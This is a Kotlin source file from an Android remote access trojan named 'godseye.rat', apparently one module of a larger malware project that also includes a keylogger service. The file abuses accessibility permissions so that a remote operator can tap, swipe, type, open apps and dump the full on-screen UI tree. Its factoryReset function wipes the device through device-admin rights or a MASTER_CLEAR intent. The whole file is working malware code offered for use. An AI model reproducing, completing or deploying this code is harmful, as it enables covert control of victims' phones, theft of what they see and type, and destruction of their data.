package com.godseye.rat

import android.annotation.RequiresApi

import android.annotation.RequiresApi

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.content.Context
import android.content.Intent
import android.graphics.Path
import android.os.Build
import android.os.Bundle
import android.view.accessibility.AccessibilityNodeInfo


/**
 * Screen interaction commands routed through the same KeylogService
 * (which is already an AccessibilityService). All calls here are
 * called from Cmd.kt and forwarded to the live service instance.
 */
object ScreenInteract {

    // The live service instance — set in KeylogService.onServiceConnected()
    @Volatile var svc: AccessibilityService? = null

    // ── Tap ──────────────────────────────────────────────────────────────
    fun tap(x: Float, y: Float): String {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N)
            return err("tap", "requires API 24+")
        val s = svc ?: return err("tap", "accessibility_not_connected")
        return try {
            val path = Path().also { it.moveTo(x, y) }
            val stroke = GestureDescription.StrokeDescription(path, 0L, 50L)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()
            s.dispatchGesture(gesture, null, null)
            ok("tap", "x=$x y=$y")
        } catch (t: Throwable) { err("tap", t.message ?: "fail") }
    }

    // ── Swipe ─────────────────────────────────────────────────────────────
    fun swipe(x1: Float, y1: Float, x2: Float, y2: Float, durationMs: Long = 300): String {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N)
            return err("swipe", "requires API 24+")
        val s = svc ?: return err("swipe", "accessibility_not_connected")
        return try {
            val path = Path().also { it.moveTo(x1, y1); it.lineTo(x2, y2) }
            val stroke = GestureDescription.StrokeDescription(path, 0L, durationMs)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()
            s.dispatchGesture(gesture, null, null)
            ok("swipe", "from=($x1,$y1) to=($x2,$y2) dur=${durationMs}ms")
        } catch (t: Throwable) { err("swipe", t.message ?: "fail") }
    }

    // ── Long press ────────────────────────────────────────────────────────
    fun longPress(x: Float, y: Float): String {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N)
            return err("long_press", "requires API 24+")
        val s = svc ?: return err("long_press", "accessibility_not_connected")
        return try {
            val path = Path().also { it.moveTo(x, y) }
            val stroke = GestureDescription.StrokeDescription(path, 0L, 1000L)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()
            s.dispatchGesture(gesture, null, null)
            ok("long_press", "x=$x y=$y")
        } catch (t: Throwable) { err("long_press", t.message ?: "fail") }
    }

    // ── Type text into focused field ──────────────────────────────────────
    fun typeText(text: String): String {
        val s = svc ?: return err("type_text", "accessibility_not_connected")
        return try {
            val root = s.rootInActiveWindow ?: return err("type_text", "no_window")
            val focused = findFocused(root)
            if (focused != null) {
                val args = Bundle()
                args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
                focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
                ok("type_text", "typed ${text.length} chars")
            } else {
                err("type_text", "no_focused_field")
            }
        } catch (t: Throwable) { err("type_text", t.message ?: "fail") }
    }

    // ── Global actions ────────────────────────────────────────────────────
    fun pressBack(): String {
        val s = svc ?: return err("back", "accessibility_not_connected")
        s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK)
        return ok("back", "sent")
    }

    fun pressHome(): String {
        val s = svc ?: return err("home", "accessibility_not_connected")
        s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME)
        return ok("home", "sent")
    }

    fun pressRecents(): String {
        val s = svc ?: return err("recents", "accessibility_not_connected")
        s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_RECENTS)
        return ok("recents", "sent")
    }

    fun pressNotifications(): String {
        val s = svc ?: return err("notif_shade", "accessibility_not_connected")
        s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_NOTIFICATIONS)
        return ok("notif_shade", "sent")
    }

    // ── Open any app by package name ──────────────────────────────────────
    fun openApp(ctx: Context, pkg: String): String {
        return try {
            val intent = ctx.packageManager.getLaunchIntentForPackage(pkg)
                ?: return err("open_app", "package_not_found: $pkg")
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(intent)
            ok("open_app", pkg)
        } catch (t: Throwable) { err("open_app", t.message ?: "fail") }
    }

    // ── Dump current screen UI tree ───────────────────────────────────────
    fun dumpScreen(): String {
        val s = svc ?: return err("screen_dump", "accessibility_not_connected")
        return try {
            val root = s.rootInActiveWindow ?: return err("screen_dump", "no_window")
            val sb = StringBuilder()
            dumpNode(root, sb, 0)
            org.json.JSONObject()
                .put("type", "screen_dump")
                .put("pkg", root.packageName ?: "")
                .put("tree", sb.toString().take(32_000))
                .toString()
        } catch (t: Throwable) { err("screen_dump", t.message ?: "fail") }
    }

    // ── Click node by text ────────────────────────────────────────────────
    fun clickText(text: String): String {
        val s = svc ?: return err("click_text", "accessibility_not_connected")
        return try {
            val root = s.rootInActiveWindow ?: return err("click_text", "no_window")
            val node = findByText(root, text)
                ?: return err("click_text", "text_not_found: $text")
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
            ok("click_text", text)
        } catch (t: Throwable) { err("click_text", t.message ?: "fail") }
    }

    // ── Factory reset ─────────────────────────────────────────────────────
    fun factoryReset(ctx: Context): String {
        return try {
            // DPM path — requires device admin which we request in PermActivity
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE)
                    as android.app.admin.DevicePolicyManager
            val comp = android.content.ComponentName(ctx, RatAdminReceiver::class.java)
            if (dpm.isAdminActive(comp)) {
                dpm.wipeData(0)
                ok("factory_reset", "wipe_initiated")
            } else {
                // Fallback: Recovery intent (works without admin on some OEMs)
                val i = Intent("android.intent.action.MASTER_CLEAR")
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                ctx.startActivity(i)
                ok("factory_reset", "recovery_intent_sent")
            }
        } catch (t: Throwable) { err("factory_reset", t.message ?: "fail") }
    }

    // ── Helpers ───────────────────────────────────────────────────────────
    private fun findFocused(node: AccessibilityNodeInfo?): AccessibilityNodeInfo? {
        node ?: return null
        if (node.isFocused && node.isEditable) return node
        for (i in 0 until node.childCount) {
            val r = findFocused(node.getChild(i))
            if (r != null) return r
        }
        return null
    }

    private fun findByText(node: AccessibilityNodeInfo?, text: String): AccessibilityNodeInfo? {
        node ?: return null
        val nodeText = node.text?.toString() ?: ""
        if (nodeText.contains(text, ignoreCase = true) && node.isClickable) return node
        for (i in 0 until node.childCount) {
            val r = findByText(node.getChild(i), text)
            if (r != null) return r
        }
        return null
    }

    private fun dumpNode(node: AccessibilityNodeInfo?, sb: StringBuilder, depth: Int) {
        node ?: return
        val indent = "  ".repeat(depth)
        sb.append("$indent[${node.className}]")
        if (!node.text.isNullOrEmpty()) sb.append(" text=\"${node.text}\"")
        if (!node.contentDescription.isNullOrEmpty()) sb.append(" desc=\"${node.contentDescription}\"")
        if (node.isClickable) sb.append(" clickable")
        if (node.isEditable) sb.append(" editable")
        sb.append("\n")
        for (i in 0 until node.childCount) dumpNode(node.getChild(i), sb, depth + 1)
    }

    private fun ok(type: String, detail: String) =
        org.json.JSONObject().put("type", type).put("status", "ok").put("detail", detail).toString()

    private fun err(type: String, msg: String) =
        org.json.JSONObject().put("type", type).put("error", msg).toString()
}
